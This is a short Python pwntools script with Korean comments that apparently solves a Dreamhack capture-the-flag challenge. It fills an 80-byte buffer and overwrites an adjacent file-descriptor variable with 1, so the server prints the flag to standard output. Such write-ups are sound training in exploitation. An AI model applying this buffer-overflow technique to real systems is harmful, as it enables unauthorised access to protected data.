from pwn import *

# 드림핵 서버 연결
p = remote('host3.dreamhack.games', 18601)

# buf (80바이트)를 아무 값이나 채움
payload = b"A" * 80

# 바로 뒤에 올 tmp_fd 변수를 1 (stdout)로 덮음
# 어셈블리에서 tmp_fd 위치가 rbp-0x10이고 buf가 rbp-0x60이었으므로 거리 차이는 0x50 = 80바이트다. buf 끝나는 지점입니다.
payload += p32(1) # 4바이트 정수형 1 (stdout)

p.sendafter("Your Input: ", payload)

# 서버가 flag를 stdout으로 쏴줄 것이므로 출력 확인
print(p.recvall())
